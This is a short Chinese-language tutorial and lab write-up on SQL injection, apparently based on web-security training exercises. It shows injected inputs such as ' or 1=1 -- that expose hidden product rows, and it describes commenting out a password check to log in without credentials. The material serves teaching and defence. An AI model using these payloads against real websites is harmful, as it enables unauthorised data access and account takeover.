---
title: SQLi
date: 2026-12-16
---


# SQL 注入（SQLi）

## 原理

SQLi 又叫 SQL 注入，其原理是后端将攻击者输入的值拼接进 SQL 查询语句，使输入被当作 SQL 语法解析，导致攻击者可以获取，甚至修改数据库中的数据。

例如一个购物应用，将商品按不同类别展示。当用户点击“礼物”类别时，浏览器会请求输入：

```text
https://insecure-website.com/products?category=Gifts
```

这会导致应用程序进行 SQL 查询，从数据库中检索相关产品的详细信息：

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

该限制 `released = 1` 被用来隐藏未发布的产品。对于未发布的产品，我们可以假设 `released = 0`。

该应用程序未实现任何针对 SQL 注入攻击的防御措施。这意味着攻击者可以构造以下攻击，例如：

```text
https://insecure-website.com/products?category=Gifts'--
```

这会导致 SQL 查询：

```sql
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```

`--` 是 SQL 中的注释。这意味着查询的其余部分被解读为一条评论，实际上将其移除。在此示例中，这意味着查询不再包含 `AND released = 1`。因此，所有产品都会被展示，包括尚未发布的产品。

## 例 1：WHERE 子句中存在的 SQL 注入漏洞，允许检索隐藏数据

该题让我们将页面所有的内容显示出来，题目给我们提供了后端的 SQL 查询语句：

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

WHERE 后面是一个布尔表达式，就是在表中检索所有符合 Gifts 类别和 `released = 1` 可供显示的。

所以只要让 where 返回的为真，且我们要的内容没被过滤就可以了，所以 payload 是：

```text
' or 1=1 --
```

拼接后：

```sql
SELECT * FROM products WHERE category = ' ' or 1=1 -- ' AND released = 1
```

等价于：

```sql
SELECT * FROM products WHERE category = ' ' or 1=1
```

`1=1` 永真，所以 where 为真，所以等价于：

```sql
SELECT * FROM products
```

即查询这个表中的所有内容。

![2026_11_29_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_16_1.png)

## 例 2：允许绕过登录的 SQL 注入漏洞

该题与上一题的逻辑一样，没有过滤，直接拼接语句，查询语句相似，所以输入账号然后闭合再用注释将密码的部分注释掉，这样就可以达到免密登录的效果。

![2026_11_29_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_16_2.png)

